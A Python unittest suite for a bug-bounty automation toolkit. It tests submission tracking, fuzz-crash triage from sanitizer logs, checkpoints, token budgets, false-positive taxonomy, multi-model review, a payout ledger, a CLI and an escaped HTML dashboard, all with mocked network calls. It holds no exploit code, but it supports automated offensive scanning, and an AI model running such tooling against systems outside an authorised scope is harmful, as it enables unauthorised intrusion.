"""Lane D coverage: tonight's state machines, trackers, governors,
CLI mains, and error paths. Local files and mocks only; the one
HTTP server is loopback, network/subprocess boundaries are mocked.
"""

import contextlib
import hashlib
import io
import json
import os
import stat
import subprocess
import sys
import tempfile
import threading
import unittest
import urllib.error
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "machine"))

import ai_slop_lint  # noqa: E402
import archive_fork_probe as afp  # noqa: E402
import artex_delta as delta  # noqa: E402
import attack_path  # noqa: E402
import auto_machine as am  # noqa: E402
import autonomous as auto  # noqa: E402
import blitzstrike_filter as blitz  # noqa: E402
import budget_governor as budget  # noqa: E402
import checkpoint as ckpt  # noqa: E402
import dashboard  # noqa: E402
import foreign_benchmark as foreign  # noqa: E402
import fp_taxonomy as fp  # noqa: E402
import fuzz_pipeline as fuzz  # noqa: E402
import human_report  # noqa: E402
import knowledge_rag as rag  # noqa: E402
import mcp_server as mcp  # noqa: E402
import multi_model_review as mmr  # noqa: E402
import opplan  # noqa: E402
import outcome_ledger as ledger  # noqa: E402
import privacy_gateway as privacy  # noqa: E402
import program_trust as trust  # noqa: E402
import proof_capsule as capsule  # noqa: E402
import report as hunt_report  # noqa: E402
import sandbox_postexploit as sandbox  # noqa: E402
import self_fingerprint as fingerprint  # noqa: E402
import slim_profile_check as slim  # noqa: E402
import submission_tracker as tracker  # noqa: E402
import vault  # noqa: E402
import vulnexgg_cli as cli  # noqa: E402
import whitebox_run as whitebox  # noqa: E402


def run_main(fn, argv):
    out, err = io.StringIO(), io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        rc = fn(argv)
    return rc, out.getvalue(), err.getvalue()


class TmpCase(unittest.TestCase):
    def setUp(self):
        self._td = tempfile.TemporaryDirectory()
        self.dir = Path(self._td.name)

    def tearDown(self):
        self._td.cleanup()

    def write_json(self, name, data):
        p = self.dir / name
        p.write_text(json.dumps(data), encoding="utf-8")
        return p

    def scope(self, text="example.com\n*.example.com\n"):
        p = self.dir / "scope.txt"
        p.write_text(text, encoding="utf-8")
        return p


# ------------------------------------------------------------ slim profile
class SlimProfileTests(TmpCase):
    def test_tools_subset_and_counts(self):
        self.assertTrue(set(slim.tools("slim")) < set(slim.tools("full")))
        self.assertNotIn("nuclei", slim.tools("slim"))
        self.assertIn("nuclei", slim.tools("full"))
        self.assertEqual(len(slim.tools("slim")),
                         len(set(slim.tools("slim"))))

    def test_estimate_errors_and_opt_in_math(self):
        with self.assertRaisesRegex(ValueError, "unknown profile"):
            slim.estimate_mb("tiny")
        with self.assertRaisesRegex(ValueError, "unknown opt-in"):
            slim.estimate_mb("full", ["nope"])
        with self.assertRaisesRegex(ValueError, "slim takes no opt-ins"):
            slim.estimate_mb("slim", ["hevm"])
        base = slim.estimate_mb("full")
        boosted = slim.estimate_mb("full", ["hevm", "wake"])
        extra = slim.OPT_INS["hevm"]["est_mb"] + slim.OPT_INS["wake"]["est_mb"]
        self.assertEqual(boosted, tuple(v + extra for v in base))

    def test_shell_list_and_go_names(self):
        text = 'SLIM_GO_PACKAGES="github.com/a/httpx@latest\n\n' \
               'github.com/b/tool/v2@v2.0.0"\nOTHER="x"\n'
        pkgs = slim._shell_list(text, "SLIM_GO_PACKAGES")
        self.assertEqual(slim._go_tool_names(pkgs), ["httpx", "tool"])
        self.assertIsNone(slim._shell_list(text, "MISSING"))
        self.assertEqual(slim._go_tool_names(["example.com/x/y/"]),
                         ["y"])

    def test_check_install_sh_missing_blocks(self):
        problems = slim.check_install_sh("nothing here\n")
        joined = " ".join(problems)
        self.assertIn("no SLIM_GO_PACKAGES", joined)
        self.assertIn("no FULL_GO_PACKAGES", joined)
        self.assertIn("no SLIM_SKIP_SECTIONS", joined)
        self.assertIn("--profile", joined)
        self.assertIn("PATH note", joined)

    def test_check_install_sh_drift_detected(self):
        real = slim.INSTALL_SH.read_text(encoding="utf-8")
        self.assertEqual(slim.check_install_sh(real), [])
        drifted = real.replace("hahwul/dalfox/v2", "hahwul/dalfox-ng/v2", 1)
        problems = slim.check_install_sh(drifted)
        self.assertTrue(any("drift" in p for p in problems), problems)

    def test_invariants_and_describe(self):
        self.assertEqual(slim.check_invariants(), [])
        text = slim.describe("slim")
        self.assertIn("profile=slim", text)
        self.assertIn("opt_ins=none (slim wins)", text)
        self.assertIn("skip_sections=", text)
        full = slim.describe("full")
        self.assertIn("skip_sections=none", full)
        self.assertIn("explicit INSTALL_* only", full)

    def test_main_json_profile_and_check(self):
        rc, out, _ = run_main(slim.main, ["--json"])
        self.assertEqual(rc, 0)
        doc = json.loads(out)
        self.assertEqual(set(doc), {"slim", "full", "opt_ins"})
        self.assertIn("httpx", doc["slim"]["tools"])
        rc, out, _ = run_main(slim.main, ["--profile", "full"])
        self.assertEqual((rc, "profile=full" in out), (0, True))
        rc, out, _ = run_main(slim.main, ["--check"])
        self.assertEqual(rc, 0)
        self.assertIn("PASS", out)

    def test_main_check_failure_exit_1(self):
        with mock.patch.object(slim, "check_invariants",
                               return_value=["broken"]):
            rc, out, _ = run_main(slim.main, [])
        self.assertEqual(rc, 1)
        self.assertIn("FAIL broken", out)


# -------------------------------------------------------- submission tracker
class SubmissionTrackerTests(TmpCase):
    ENTRY = {"program": "example", "report_id": "1",
             "submitted": "2026-12-01", "severity": "HIGH"}

    def test_validate_normalizes_and_rejects(self):
        clean = tracker.validate(dict(self.ENTRY))
        self.assertEqual(clean["severity"], "high")
        self.assertEqual(clean["status"], "submitted")
        self.assertEqual(clean["last_touch"], "2026-12-01")
        for bad in ("nope", {"program": "x"},
                    {**self.ENTRY, "status": "whatever"},
                    {**self.ENTRY, "submitted": "01/12/2026"},
                    {**self.ENTRY, "appeal_deadline": "soon"}):
            with self.assertRaises(ValueError):
                tracker.validate(bad)

    def test_load_save_roundtrip_and_list_shape(self):
        path = self.dir / "tracker.json"
        self.assertEqual(tracker.load(path), [])
        tracker.save(path, [self.ENTRY])
        loaded = tracker.load(path)
        self.assertEqual(loaded[0]["report_id"], "1")
        bare = self.write_json("bare.json", [self.ENTRY])
        self.assertEqual(len(tracker.load(bare)), 1)

    def test_add_duplicate_and_update_transitions(self):
        entries = tracker.add([], self.ENTRY)
        with self.assertRaisesRegex(ValueError, "already tracked"):
            tracker.add(entries, self.ENTRY)
        # Same id, other program is a different report.
        entries = tracker.add(entries, {**self.ENTRY, "program": "other"})
        self.assertEqual(len(entries), 2)
        updated = tracker.update(entries, "1", status="acknowledged",
                                 last_touch="2026-12-20",
                                 appeal_deadline="2027-01-05",
                                 note="triager replied")
        first = [e for e in updated if e["program"] == "example"][0]
        self.assertEqual(first["status"], "acknowledged")
        self.assertEqual(first["appeal_deadline"], "2027-01-05")
        cleared = tracker.update(updated, 1, appeal_deadline="")
        self.assertEqual(cleared[0]["appeal_deadline"], "")
        with self.assertRaisesRegex(ValueError, "not tracked"):
            tracker.update(entries, "missing")

    def test_due_followup_appeal_and_closed(self):
        entries = [
            tracker.validate(self.ENTRY),
            tracker.validate({"program": "example", "report_id": "2",
                              "submitted": "2026-12-20",
                              "status": "appeal_window",
                              "appeal_deadline": "2026-12-30"}),
            tracker.validate({"program": "example", "report_id": "3",
                              "submitted": "2026-11-01",
                              "status": "paid",
                              "appeal_deadline": "2026-12-29"}),
            tracker.validate({"program": "example", "report_id": "4",
                              "submitted": "2026-12-25"}),
        ]
        items = tracker.due(entries, today="2026-12-28")
        by_id = {i["report_id"]: i for i in items}
        self.assertEqual(set(by_id), {"1", "2"})
        self.assertEqual(by_id["1"]["action"], "follow_up")
        self.assertEqual(by_id["1"]["quiet_days"], 27)
        self.assertEqual(by_id["1"]["next_due"], "2026-12-15")
        self.assertTrue(by_id["1"]["urgent"])  # still unacknowledged
        self.assertEqual(by_id["2"]["days_left"], 2)
        self.assertTrue(by_id["2"]["urgent"])
        # Appeal further out than a week does not surface early.
        far = tracker.due([tracker.validate(
            {"program": "e", "report_id": "9", "submitted": "2026-12-27",
             "status": "appeal_window",
             "appeal_deadline": "2027-02-01"})], today="2026-12-28")
        self.assertEqual(far, [])

    def test_cli_add_update_due_list_and_errors(self):
        path = str(self.dir / "t.json")
        rc, out, _ = run_main(tracker.main, [
            "add", path, "--program", "example", "--report-id", "7",
            "--submitted", "2026-12-01", "--severity", "high"])
        self.assertEqual((rc, "tracked 1" in out), (0, True))
        rc, out, _ = run_main(tracker.main, [
            "update", path, "--report-id", "7", "--status", "triaged"])
        self.assertEqual((rc, out.strip()), (0, "updated"))
        rc, out, _ = run_main(tracker.main,
                              ["due", path, "--today", "2026-12-28"])
        self.assertEqual(json.loads(out)[0]["action"], "follow_up")
        rc, out, _ = run_main(tracker.main, ["list", path])
        self.assertEqual(json.loads(out)[0]["status"], "triaged")
        rc, _, err = run_main(tracker.main, ["bogus", path])
        self.assertEqual(rc, 2)
        rc, _, _ = run_main(tracker.main, ["add"])
        self.assertEqual(rc, 2)
        rc, out, _ = run_main(tracker.main, ["self-test"])
        self.assertEqual(rc, 0)
        self.assertIn("4/4 PASS", out)
        rc, _, err = run_main(tracker.main, [
            "add", path, "--program", "example", "--report-id", "7",
            "--submitted", "2026-12-01"])
        self.assertEqual(rc, 2)
        self.assertIn("already tracked", err)


# -------------------------------------------------------------- fuzz pipeline
class FuzzPipelineTests(TmpCase):
    def test_state_machine_full_walk_and_done(self):
        state = fuzz.init_state("parser", "2.0")
        self.assertEqual(fuzz.status(state)["stage"], "build")
        self.assertFalse(fuzz.advance(state, "")["ok"])
        for stage in fuzz.STAGES[:-1]:
            result = fuzz.advance(state, f"{stage}.out", note="ok")
            self.assertEqual(result["completed"], stage)
        self.assertEqual(state["stage"], "done")
        self.assertFalse(fuzz.advance(state, "more")["ok"])
        status = fuzz.status(state)
        self.assertEqual(status["completed"], fuzz.STAGES[:-1])
        self.assertEqual(len(state["notes"]), len(fuzz.STAGES) - 1)

    def test_parse_crash_classes(self):
        cases = [
            ("ERROR: AddressSanitizer: attempting double-free on 0x1",
             "double-free"),
            ("ERROR: AddressSanitizer: attempting free on 0x1",
             "unknown"),
            ("double-free detected", "double-free"),
            ("runtime error: shift exponent 33 is too large",
             "invalid-shift"),
            ("runtime error: misaligned address 0x1 for type int",
             "misalignment"),
            ("runtime error: applying non-zero offset 8 to null pointer",
             "null-dereference"),
            ("runtime error: load of address 0x1 with insufficient space "
             "for object", "object-size-overflow"),
            ("SEGV on unknown address 0x0", "segv"),
            ("allocation-size-too-big: 0x100000000", "allocation-size-too-big"),
            ("Out of memory: allocation failed", "out-of-memory"),
            ("timeout after 25s", "timeout"),
            ("plain crash, no sanitizer", "unknown"),
        ]
        for text, expected in cases:
            self.assertEqual(fuzz.parse_crash(text)["bug_class"], expected,
                             text)

    def test_parse_frames_access_and_hash(self):
        crash = fuzz.parse_crash(fuzz.SAMPLE_ASAN)
        self.assertEqual(crash["access"], "write")
        self.assertEqual(crash["access_size"], 4)
        self.assertEqual(crash["faulting_function"], "parse_header")
        self.assertEqual(len(crash["stack_hash"]), 16)
        empty = fuzz.parse_crash("nothing")
        self.assertEqual((empty["stack_hash"], empty["access_size"]),
                         ("", 0))

    def test_classify_bands_and_write_raise(self):
        stack_write = fuzz.triage(
            "ERROR: AddressSanitizer: stack-buffer-overflow\n"
            "WRITE of size 8\n    #0 0x1 in copy a.c:1\n",
            reachable="file")
        self.assertEqual(stack_write["band"], "core")
        self.assertIn("write access raises", stack_write["note"])
        oom = fuzz.triage("out-of-memory", reachable="file")
        self.assertEqual((oom["band"], oom["verdict"]), ("no", "discard"))
        unknown_class = fuzz.classify(
            {"bug_class": "weird-new-class", "access": "read"},
            reachable="file")
        self.assertEqual(unknown_class["verdict"], "note_only")

    def test_dedupe_groups_and_no_stack(self):
        result = fuzz.dedupe([fuzz.SAMPLE_ASAN, fuzz.SAMPLE_ASAN,
                              "segv one", "timeout two"])
        self.assertEqual(result["total"], 4)
        self.assertEqual(result["unique"], 3)
        self.assertEqual(result["groups"][0]["count"], 2)

    def test_cli_init_advance_status_triage_dedupe(self):
        state = str(self.dir / "state.json")
        rc, out, _ = run_main(fuzz.main, ["init", state, "--target",
                                          "parser", "--version", "1"])
        self.assertEqual(json.loads(out)["stage"], "build")
        rc, out, _ = run_main(fuzz.main, ["advance", state,
                                          "--artifact", "build.log",
                                          "--note", "built"])
        self.assertEqual(json.loads(out)["next"], "seed")
        rc, out, _ = run_main(fuzz.main, ["status", state])
        self.assertEqual(json.loads(out)["completed"], ["build"])
        log = self.dir / "crash.log"
        log.write_text(fuzz.SAMPLE_ASAN)
        rc, out, _ = run_main(fuzz.main, ["triage", str(log),
                                          "--reachable", "web"])
        self.assertEqual(json.loads(out)["verdict"], "report")
        rc, out, _ = run_main(fuzz.main, ["dedupe", str(log), str(log)])
        self.assertEqual(json.loads(out)["unique"], 1)
        rc, out, _ = run_main(fuzz.main, ["self-test"])
        self.assertTrue(json.loads(out)["ok"])
        # Advancing a finished pipeline exits 1 through the CLI.
        done = fuzz.init_state("x")
        for stage in fuzz.STAGES[:-1]:
            fuzz.advance(done, stage)
        done_path = self.write_json("done.json", done)
        rc, out, _ = run_main(fuzz.main, ["advance", str(done_path),
                                          "--artifact", "late"])
        self.assertEqual(rc, 1)


# ----------------------------------------------------------------- checkpoint
class CheckpointTests(TmpCase):
    STATE = {"hunt_id": "h1", "current_phase": "hunt",
             "phases": {"scope": {"status": "done",
                                  "artifacts": ["scope.md"]},
                        "hunt": {"status": "active", "artifacts": []}}}

    def test_make_verify_tamper_and_bad_shapes(self):
        cp = ckpt.make_checkpoint(self.STATE)
        self.assertTrue(ckpt.verify(cp)["ok"])
        cp["state"]["current_phase"] = "report"
        self.assertFalse(ckpt.verify(cp)["ok"])
        self.assertIn("hash mismatch", ckpt.verify(cp)["reason"])
        self.assertFalse(ckpt.verify({"tool": "other"})["ok"])
        self.assertFalse(ckpt.verify(
            {"tool": "checkpoint.py", "state": "nope"})["ok"])
        self.assertFalse(ckpt.verify("not a dict")["ok"])

    def test_snapshot_is_deep_copy(self):
        state = json.loads(json.dumps(self.STATE))
        cp = ckpt.make_checkpoint(state)
        state["phases"]["scope"]["artifacts"].append("late.md")
        self.assertTrue(ckpt.verify(cp)["ok"])

    def test_resume_plan_missing_and_present(self):
        (self.dir / "scope.md").write_text("scope")
        cp = ckpt.make_checkpoint(self.STATE)
        plan = ckpt.resume_plan(cp, base_dir=self.dir)
        self.assertEqual(plan["redo_phases"], [])
        self.assertEqual(plan["resume_phase"], "hunt")
        plan = ckpt.resume_plan(cp, base_dir=self.dir / "gone")
        self.assertEqual(plan["redo_phases"], ["scope"])
        self.assertEqual(plan["phases"]["scope"]["missing"], ["scope.md"])
        bad = ckpt.resume_plan({"tool": "x"})
        self.assertFalse(bad["ok"])

    def test_cli_write_verify_resume_and_errors(self):
        (self.dir / "scope.md").write_text("scope")
        state = self.write_json("state.json", self.STATE)
        out = self.dir / "cp.json"
        rc, text, _ = run_main(ckpt.main, ["write", str(state), str(out)])
        self.assertEqual(rc, 0)
        self.assertIn("checkpoint h1 at hunt", text)
        rc, text, _ = run_main(ckpt.main, ["verify", str(out)])
        self.assertTrue(json.loads(text)["ok"])
        restored = self.dir / "restored.json"
        rc, text, _ = run_main(ckpt.main,
                               ["resume", str(out), str(restored)])
        self.assertEqual(rc, 0)
        self.assertEqual(json.loads(restored.read_text())["hunt_id"], "h1")
        # Tampered file: verify and resume both refuse with exit 1.
        doc = json.loads(out.read_text())
        doc["state"]["current_phase"] = "report"
        out.write_text(json.dumps(doc))
        rc, _, _ = run_main(ckpt.main, ["verify", str(out)])
        self.assertEqual(rc, 1)
        rc, _, _ = run_main(ckpt.main,
                            ["resume", str(out), str(restored)])
        self.assertEqual(rc, 1)
        rc, _, _ = run_main(ckpt.main, ["verify", str(self.dir / "nope")])
        self.assertEqual(rc, 2)
        rc, _, _ = run_main(ckpt.main, ["bogus"])
        self.assertEqual(rc, 2)
        rc, text, _ = run_main(ckpt.main, ["self-test"])
        self.assertEqual(rc, 0)
        self.assertIn("4/4 PASS", text)


# ------------------------------------------------------------- budget governor
class BudgetGovernorTests(TmpCase):
    def test_states_actions_and_lane_gate(self):
        ok = budget.check({}, {"tokens": 100})
        self.assertEqual(ok["state"], "ok")
        self.assertTrue(ok["may_open_new_lane"])
        warn = budget.check({"tokens": 100}, {"tokens": 80})
        self.assertEqual(warn["budgets"]["tokens"]["state"], "warn")
        self.assertIn("cheaper model tier", warn["actions"][0])
        spent = budget.check({}, {"minutes": 9999, "tokens": 1_900_000})
        self.assertEqual(spent["state"], "spent")
        self.assertFalse(spent["may_open_new_lane"])
        self.assertEqual(spent["budgets"]["minutes"]["remaining"], 0.0)
        self.assertTrue(any("write checkpoint" in a
                            for a in spent["actions"]))
        custom = budget.check({"widgets": 10, "parallel_lanes": 2},
                              {"widgets": 9})
        self.assertIn("degrade gracefully", custom["actions"][0])

    def test_invalid_budget_and_usage(self):
        with self.assertRaisesRegex(ValueError, "must be positive"):
            budget.check({"tokens": 0}, {})
        with self.assertRaisesRegex(ValueError, "must be positive"):
            budget.check({"tokens": "lots"}, {})
        with self.assertRaisesRegex(ValueError, "must not be negative"):
            budget.check({}, {"tokens": -1})

    def test_cli_check_self_test_and_errors(self):
        b = self.write_json("b.json", {"tokens": 100})
        u = self.write_json("u.json", {"tokens": 50})
        rc, out, _ = run_main(budget.main, ["check", str(b), str(u)])
        self.assertEqual((rc, json.loads(out)["state"]), (0, "ok"))
        u.write_text(json.dumps({"tokens": 100}))
        rc, out, _ = run_main(budget.main, ["check", str(b), str(u)])
        self.assertEqual(rc, 1)
        rc, _, err = run_main(budget.main,
                              ["check", str(b), str(self.dir / "no")])
        self.assertEqual(rc, 2)
        rc, out, _ = run_main(budget.main, ["self-test"])
        self.assertIn("4/4 PASS", out)
        rc, _, _ = run_main(budget.main, [])
        self.assertEqual(rc, 2)


# --------------------------------------------------------------- fp taxonomy
class FpTaxonomyTests(TmpCase):
    def test_classify_each_cause_family(self):
        cases = {
            "own account only, no boundary crossed":
                "auth_boundary_misread",
            "documented behavior, by design": "intended_behavior",
            "deprecated endpoint, 404 now": "stale_surface",
            "seed data in staging only": "test_fixture",
            "nuclei scanner pattern match": "scanner_pattern_match",
            "duplicate of the same root cause": "duplicate_root_cause",
            "speculative impact, could theoretically chain":
                "impact_overclaim",
            "proxy artifact, local only": "environment_artifact",
        }
        for text, cause in cases.items():
            result = fp.classify({"title": text})
            self.assertEqual(result["cause"], cause, text)
            self.assertTrue(result["rule"])
        self.assertEqual(fp.classify({})["cause"], "unclassified")
        self.assertIsNone(fp.classify({"title": "odd"})["rule"])

    def test_propose_rules_threshold_and_classify_fallback(self):
        entries = ([{"cause": "stale_surface"}] * 2
                   + [{"title": "scanner false positive from tool"}] * 3
                   + [{"cause": "made_up_cause"}] * 5)
        result = fp.propose_rules(entries, threshold=3)
        self.assertEqual(result["counts"],
                         {"stale_surface": 2, "scanner_pattern_match": 3})
        self.assertEqual([p["cause"] for p in result["proposals"]],
                         ["scanner_pattern_match"])
        self.assertEqual(fp.propose_rules(entries, threshold=2)
                         ["proposals"][0]["count"], 3)

    def test_cli_classify_rules_and_errors(self):
        finding = self.write_json(
            "f.json", {"title": "reflected, escaped, no execution"})
        rc, out, _ = run_main(fp.main, ["classify", str(finding)])
        self.assertEqual(json.loads(out)["cause"],
                         "reflection_without_execution")
        fps = self.dir / "fps.jsonl"
        fps.write_text("\n".join(
            json.dumps({"cause": "test_fixture"}) for _ in range(3)) + "\n\n")
        rc, out, _ = run_main(fp.main, ["rules", str(fps),
                                        "--threshold", "2"])
        self.assertEqual(json.loads(out)["proposals"][0]["count"], 3)
        rc, out, _ = run_main(fp.main, ["self-test"])
        self.assertIn("4/4 PASS", out)
        rc, _, _ = run_main(fp.main, ["classify", str(self.dir / "no")])
        self.assertEqual(rc, 2)
        rc, _, _ = run_main(fp.main, ["bogus"])
        self.assertEqual(rc, 2)


# ----------------------------------------------------------- multi-model review
class MultiModelReviewTests(TmpCase):
    def test_decisions_and_consensus(self):
        ship = mmr.compare([
            {"model": "a", "valid": True, "severity": "medium",
             "confidence": 1.0},
            {"model": "b", "valid": True, "severity": "high",
             "confidence": 0.0}])
        self.assertEqual(ship["decision"], "ship")
        self.assertEqual(ship["consensus_severity"], "medium")
        gap = mmr.compare([
            {"valid": True, "severity": "critical"},
            {"valid": True, "severity": "low"}])
        self.assertEqual(gap["decision"], "manual_review")
        self.assertEqual(gap["severity_gap_bands"], 3)
        self.assertIn("severity gap of 3 bands", gap["reasons"])
        kill = mmr.compare([
            {"valid": False, "severity": "info"},
            {"valid": False, "severity": "info"}])
        self.assertEqual((kill["decision"], kill["consensus_severity"]),
                         ("kill", "info"))
        self.assertEqual(kill["reasons"], ["models agree"])
        self.assertEqual(kill["models"], ["unnamed", "unnamed"])

    def test_validation_errors(self):
        with self.assertRaisesRegex(ValueError, "at least two"):
            mmr.compare([{"valid": True, "severity": "low"}])
        with self.assertRaisesRegex(ValueError, "at least two"):
            mmr.compare("nope")
        for bad in ("nope",
                    {"valid": True, "severity": "severe"},
                    {"valid": "yes", "severity": "low"},
                    {"valid": True, "severity": "low",
                     "confidence": 1.5}):
            with self.assertRaises(ValueError):
                mmr.compare([bad, {"valid": True, "severity": "low"}])

    def test_cli_compare_shapes_and_exit_codes(self):
        verdicts = [{"model": "a", "valid": True, "severity": "high"},
                    {"model": "b", "valid": False, "severity": "high"}]
        path = self.write_json("v.json", {"verdicts": verdicts})
        rc, out, _ = run_main(mmr.main, ["compare", str(path)])
        self.assertEqual(rc, 1)  # manual review
        self.assertTrue(json.loads(out)["validity_split"])
        path.write_text(json.dumps(verdicts[:1] * 2))
        rc, _, _ = run_main(mmr.main, ["compare", str(path)])
        self.assertEqual(rc, 0)
        rc, out, _ = run_main(mmr.main, ["self-test"])
        self.assertIn("3/3 PASS", out)
        rc, _, _ = run_main(mmr.main, ["compare", str(self.dir / "no")])
        self.assertEqual(rc, 2)
        rc, _, _ = run_main(mmr.main, [])
        self.assertEqual(rc, 2)


# -------------------------------------------------------------- outcome ledger
class OutcomeLedgerTests(TmpCase):
    def test_validate_and_record_load(self):
        path = self.dir / "deep" / "ledger.jsonl"
        self.assertEqual(ledger.load(path), [])
        clean = ledger.record(path, {"class": "idor",
                                     "verdict": "PAID",
                                     "payout_usd": 250,
                                     "severity": "High"})
        self.assertEqual(clean["verdict"], "paid")
        self.assertEqual(clean["payout_usd"], 250.0)
        ledger.record(path, {"class": "xss", "verdict": "duplicate"})
        entries = ledger.load(path)
        self.assertEqual(len(entries), 2)
        for bad in ("nope", {"verdict": "paid"},
                    {"class": "idor", "verdict": "meh"},
                    {"class": "idor", "verdict": "paid",
                     "payout_usd": -5},
                    {"class": "idor", "verdict": "paid",
                     "payout_usd": "lots"}):
            with self.assertRaises(ValueError):
                ledger.validate_outcome(bad)

    def test_weights_clamp_and_apply(self):
        entries = [ledger.validate_outcome(e) for e in (
            [{"class": "idor", "verdict": "duplicate"}] * 20
            + [{"class": "rce", "verdict": "paid", "payout_usd": 10}] * 20)]
        weights = ledger.class_weights(entries)
        self.assertGreaterEqual(weights["idor"]["multiplier"], 0.7)
        self.assertLessEqual(weights["rce"]["multiplier"], 1.3)
        self.assertEqual(weights["idor"]["duplicate_rate"], 1.0)
        ranked = ledger.apply_to_hypotheses(
            [{"id": "b", "class": "idor", "score": 90},
             {"id": "a", "class": "rce", "score": 90},
             {"id": "c", "class": "new", "score": 500}], entries)
        scores = {h["id"]: h["score"] for h in ranked}
        self.assertEqual(scores, {"a": 100.0, "b": 63.0, "c": 100.0})
        self.assertEqual([h["rank"] for h in ranked], [1, 2, 3])
        rce = [h for h in ranked if h["id"] == "a"][0]
        self.assertIn("20/20 accepted", rce["outcome_evidence"])
        summary = ledger.summary(entries)
        self.assertEqual(summary["outcomes"], 40)
        self.assertEqual(summary["paid_usd"], 200.0)

    def test_cli_record_weights_apply_and_errors(self):
        path = str(self.dir / "l.jsonl")
        rc, out, _ = run_main(ledger.main, [
            "record", path, "--class", "idor", "--verdict", "paid",
            "--program", "example", "--payout-usd", "125.5"])
        self.assertEqual(json.loads(out)["payout_usd"], 125.5)
        rc, out, _ = run_main(ledger.main, ["weights", path])
        self.assertEqual(json.loads(out)["outcomes"], 1)
        hyps = self.write_json("h.json", {"hypotheses": [
            {"id": "a", "class": "idor", "score": 50}]})
        rc, out, _ = run_main(ledger.main, ["apply", path, str(hyps)])
        self.assertEqual(json.loads(out)[0]["rank"], 1)
        rc, out, _ = run_main(ledger.main, ["self-test"])
        self.assertIn("5/5 PASS", out)
        rc, _, _ = run_main(ledger.main, [])
        self.assertEqual(rc, 2)
        rc, _, _ = run_main(ledger.main, ["record", path, "--class"])
        self.assertEqual(rc, 2)
        rc, _, _ = run_main(ledger.main, ["bogus", path])
        self.assertEqual(rc, 2)


# ---------------------------------------------------------------- vulnexgg cli
class VulnexggCliTests(TmpCase):
    def test_help_unknown_and_repo_root(self):
        for argv in ([], ["-h"], ["--help"]):
            rc, out, _ = run_main(cli.main, argv)
            self.assertEqual(rc, 0)
            self.assertIn("vulnexgg update", out)
        rc, _, err = run_main(cli.main, ["frobnicate"])
        self.assertEqual(rc, 2)
        self.assertIn("unknown command: frobnicate", err)
        self.assertEqual(cli.repo_root(), ROOT)

    def test_update_success_with_drift_check(self):
        drift = self.dir / "tools-ci"
        drift.mkdir()
        (drift / "update_upstreams.py").write_text("print('drift ok')\n")
        calls = []

        def fake_run(cmd, **kw):
            calls.append(cmd)
            return subprocess.CompletedProcess(cmd, 0, "pulled\n", "")

        with mock.patch.object(cli.subprocess, "run", side_effect=fake_run):
            rc, out, _ = run_main(cli.main,
                                  ["update", "--repo", str(self.dir)])
        self.assertEqual(rc, 0)
        self.assertIn("pulled", out)
        self.assertIn("upstream drift check", out)
        self.assertEqual(calls[0][:4],
                         ["git", "-C", str(self.dir), "pull"])
        self.assertEqual(len(calls), 2)

    def test_update_pull_failure_stops(self):
        fail = subprocess.CompletedProcess([], 3, "", "diverged\n")
        with mock.patch.object(cli.subprocess, "run", return_value=fail):
            rc, out, err = run_main(cli.update, ["--repo", str(self.dir)])
        self.assertEqual(rc, 3)
        self.assertIn("diverged", out)
        self.assertIn("nothing was overwritten", err)

    def test_update_without_drift_script(self):
        ok = subprocess.CompletedProcess([], 0, "already up to date", "")
        with mock.patch.object(cli.subprocess, "run", return_value=ok):
            rc, out, _ = run_main(cli.update, ["--repo", str(self.dir)])
        self.assertEqual(rc, 0)
        self.assertNotIn("drift", out)

    def test_dispatch_to_subcommands(self):
        # lint + report + rag + dashboard run for real on tmp files.
        doc = self.dir / "note.md"
        doc.write_text("Plain words here for the first line of the note.\n"
                       "Second plain line with enough words in it too.\n"
                       "Third plain line, still ordinary prose throughout.\n"
                       "- fourth line as a list item in the note\n")
        rc, out, _ = run_main(cli.main, ["lint", str(doc)])
        self.assertEqual(rc, 0)
        self.assertIn("clean", out)
        finding = self.write_json("finding.json", {
            "title": "IDOR on invoice", "target": "example.com",
            "summary": "Account B read account A invoice.",
            "impact": "Other users invoices are readable.",
            "steps": ["Log in as B.", "Request invoice 1."],
            "negative_control": "Invoice 99999 returns 404 while invoice 1 "
               "returns the other account record in full."})
        rc, out, err = run_main(cli.main, ["report", str(finding)])
        self.assertEqual(rc, 0)
        self.assertIn("# IDOR on invoice", out)
        dash = self.dir / "dash.html"
        rc, out, _ = run_main(cli.main, ["dashboard", "--out", str(dash)])
        self.assertEqual(rc, 0)
        self.assertTrue(dash.is_file())
        # status reads the observability log (missing file is fine).
        rc, out, _ = run_main(cli.main,
                              ["status", "--log", str(self.dir / "e.jsonl")])
        self.assertEqual(rc, 0)
        self.assertIsInstance(json.loads(out), dict)

    def test_dispatch_mocked_modules(self):
        import daemon
        import packet_recorder
        with mock.patch.object(daemon, "main", return_value=7) as dm, \
                mock.patch.object(packet_recorder, "main",
                                  return_value=8) as pm, \
                mock.patch.object(mcp, "main", return_value=None) as mm:
            self.assertEqual(cli.main(["daemon", "list"]), 7)
            self.assertEqual(cli.main(["record", "x"]), 8)
            self.assertEqual(cli.main(["mcp"]), 0)
        dm.assert_called_once_with(["list"])
        pm.assert_called_once_with(["x"])
        mm.assert_called_once_with()
        with mock.patch.object(auto, "main", return_value=5), \
                mock.patch.object(delta, "main", return_value=6), \
                mock.patch.object(rag, "main", return_value=4):
            self.assertEqual(cli.main(["auto", "status"]), 5)
            self.assertEqual(cli.main(["delta", "triage", "f"]), 6)
            self.assertEqual(cli.main(["rag", "query", "x"]), 4)


# ------------------------------------------------------------------- dashboard
class DashboardTests(TmpCase):
    def test_load_json_and_collect_shapes(self):
        self.assertEqual(dashboard.load_json(None, {"a": 1}), {"a": 1})
        bad = self.dir / "bad.json"
        bad.write_text("{nope")
        self.assertEqual(dashboard.load_json(bad, []), [])
        state = self.write_json("s.json", {"target": "t<1>",
                                           "phase": "hunt",
                                           "coverage": {"idor": "done"}})
        queue = self.write_json("q.json", {"jobs": [
            {"id": "j1", "target": "t", "status": "queued",
             "stages_done": ["recon", "hunt"]}]})
        findings = self.write_json("f.json", {"findings": [
            {"title": "<b>x</b>", "status": "candidate",
             "severity": "high"}]})
        ev = self.dir / "evidence"
        (ev / "sub").mkdir(parents=True)
        (ev / "a.txt").write_text("a")
        (ev / "sub" / "b.txt").write_text("b")
        data = dashboard.collect(state, queue, findings, ev)
        self.assertEqual(data["target"], "t<1>")
        self.assertEqual(len(data["evidence"]), 2)
        page = dashboard.render(data)
        self.assertIn("t&lt;1&gt;", page)
        self.assertIn("&lt;b&gt;x&lt;/b&gt;", page)
        self.assertIn("recon,hunt", page)
